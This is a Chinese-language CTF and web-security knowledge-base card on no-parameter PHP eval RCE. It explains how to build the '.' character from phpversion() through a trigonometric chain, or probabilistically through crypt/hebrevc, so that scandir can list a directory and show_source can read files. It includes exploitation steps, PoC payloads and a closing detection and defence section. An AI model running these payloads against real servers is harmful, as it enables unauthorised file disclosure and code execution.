---
id: web-php-rce-no-quote-dot-construction-phpversion-crypt
title: 无参数 RCE 构造点号 . 的备用链：phpversion 三角函数链与 crypt+hebrevc+ord+chr（localeconv/current 不可用时）
type: scenario
domain: web
path: web/php/rce
technique: php-no-param-dot-construction-phpversion-crypt
tags:
- php
- rce
- no-parameter
- no-alnum
- dot-construction
- phpversion
- crypt
- ctf
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V928
  verified_at: '2026-11-17T21:32:42+08:00'
  notes: 已对照原文与6张图核对。修正：原文 phpversion 数学链为 chr(ceil(sinh(cosh(tan(floor(sqrt(floor(phpversion()))))))))，提取时漏掉 tan() 内的 floor（原 payload 直接 tan(sqrt(7))≈-0.541 得到 chr(2) 而非点号），已补回全部 6 处并修正推导步骤（floor=7→sqrt≈2.6458→floor=2→tan(2)≈-2.1850→…→46）；crypt 链 chr(ord(hebrevc(crypt(phpversion())))) 与原文一致，概率性描述一致。localeconv/current 取点号已有 verified 卡，本卡为替代构造（dedup 中 localeconv 卡判 new，不同构造），非同链。原文未标注版本区间，PHP7.x 为链参数适配说明非 affected_versions；无 CVE。未验证点：数学链未在 PHP 环境复跑（数值已用 Python 复算）
url: /docs/web/php/rce/web-php-rce-no-quote-dot-construction-phpversion-crypt/
draft: false
kb_aliases:
- phpversion 数学链构造点号
- chr(ceil(sinh(cosh(tan(floor(sqrt(floor(phpversion()))))))))
- crypt hebrevc 取点号
- 无引号无数字 scandir 当前目录
- localeconv 被禁替代
---

## 一句话结论

在无参数 RCE 中需要把“当前目录”字符串 `.` 传给 `scandir()`，而 payload 不允许引号/数字/点号且 `localeconv()`/`current()` 不可用时，可用 `phpversion()` 的数字做数学变换凑出 ASCII 46：`chr(ceil(sinh(cosh(tan(floor(sqrt(floor(phpversion()))))))))` 在 PHP 7.x 下返回 `.`；另一条路是 `chr(ord(hebrevc(crypt(phpversion()))))` 取 `crypt()` 哈希首字符（大概率 `$`、小概率 `.`），多试几次即可得到点号。

## 原理

- `phpversion()` 无参，返回形如 `7.3.5` 的字符串，是 payload 中唯一“自带数字”的无参数据源；把它交给数值函数即可产生确定的数字序列，再经 `chr()` 变成字符。
- 原文在 PHP 7.3.5 下的推导：`floor('7.3.5') = 7` → `sqrt(7) ≈ 2.6458` → `floor(2.6458) = 2` → `tan(2) ≈ -2.1850` → `cosh(...) ≈ 4.5017` → `sinh(...) ≈ 45.0813` → `ceil(...) = 46` → `chr(46) = '.'`。注意 `tan()` 内必须先 `floor()` 把 √7 取整为 2，直接 `tan(sqrt(7))≈-0.541` 会得到 `chr(2)` 而非点号。整条链只含函数名、括号和数字运算，不含引号、点号与阿拉伯数字字面量，能通过“只允许无参函数调用”的正则。
- 链的起点是 PHP 主版本号，因此结果与 PHP 版本相关：上述参数为 PHP 7.x 调校（floor 得 7）；PHP 5.x 起点为 5、PHP 8 起点为 8，需重新调参或换链，不能直接套用。
- `crypt()` 生成哈希串，不同算法实现首字符多为 `$`（bcrypt/md5/sha）或 `.`（传统 DES 盐）；`hebrevc()` 转换后仍保留首字符，`ord()`/`chr()` 只取第一个字符。该链是概率性的，需要多次请求直到返回 `.`。
- 得到 `.` 后即可 `scandir(.)` 列当前目录、配合 `array_flip`/`array_rand` 或 `next(array_reverse(...))` 读取目标文件；与其他无参 RCE 数据入口组合使用。

## 触发条件

- 存在 `eval($_GET[...])`/`eval($_POST[...])` 入口，前置校验只允许无参函数调用（`/[^\W]+\((?R)?\)/` 类），或禁止引号、数字、点号等字符。
- `phpversion`、`floor`、`sqrt`、`tan`、`cosh`、`sinh`、`ceil`、`chr`（或 `crypt`、`hebrevc`、`ord`）未被 `disable_functions` 禁用。
- `localeconv`/`current` 等常规取 `.` 的路径被禁用或不可用。
- 目标 PHP 版本与所选数学链匹配（本文链面向 PHP 7.x）。

## 利用步骤

1. 确认无参校验形态与环境：`var_dump(phpversion());` 或报错页获取 PHP 版本，确认是 7.x。
2. 验证点号链：提交 `var_dump(chr(ceil(sinh(cosh(tan(floor(sqrt(floor(phpversion())))))))));`，返回 `string(1) "."` 即成功。
3. 用该点号列目录：`var_dump(scandir(chr(ceil(sinh(cosh(tan(floor(sqrt(floor(phpversion()))))))))));`，前两项为 `.`、`..`。
4. 组合选取文件并读取：`show_source(array_rand(array_flip(scandir(<点号链>))));` 或 `next(array_reverse(scandir(<点号链>)))`。
5. 若数学链被拦截，改用概率链：`chr(ord(hebrevc(crypt(phpversion()))))` 多次请求直到得到 `.`，再执行第 3 步。

## PoC

```php
// 确定的数学链（PHP 7.x）：
chr(ceil(sinh(cosh(tan(floor(sqrt(floor(phpversion()))))))))
// PHP 7.3.5 计算过程：floor=7, sqrt≈2.6458, floor=2, tan(2)≈-2.1850, cosh≈4.5017, sinh≈45.0813, ceil=46, chr(46)='.'

// 概率链（首字符为 . 的概率较低，需重试）：
chr(ord(hebrevc(crypt(phpversion()))))
```

```php
// 列当前目录
var_dump(scandir(chr(ceil(sinh(cosh(tan(floor(sqrt(floor(phpversion()))))))))));
```

## 变体与关联

- 常规取 `.`：`current(localeconv())`，见 [[web-php-rce-no-param-localeconv-scandir-chdir]]；本卡是其被禁用/过滤时的替代构造。
- 也可用 `getcwd()`、`dirname()`、`glob()` 等其他无参函数直接提供路径，但往往需要引号或已存在于调用链中。
- 数学链可换其他组合（幂、取整、三角函数）达到 46；关键是先确定 `floor(phpversion())` 的起点。
- 读取文件与选取手法见 [[web-php-rce-eval-function-chain-flag-selection]]。

## 检测与防御

- 检测：eval 参数中出现 `phpversion`、`sinh`、`cosh`、`tan`、`sqrt`、`floor`、`ceil`、`chr` 长链，或 `crypt`/`hebrevc` 组合；同一参数反复请求且结果变化（概率链重试）。
- 防御：不要 eval 用户输入；用 AST 分析和函数白名单而不是字符黑名单；`disable_functions` 覆盖 `phpversion`、`scandir`、`chr` 等无参构造常用函数，`open_basedir` 限制目录。
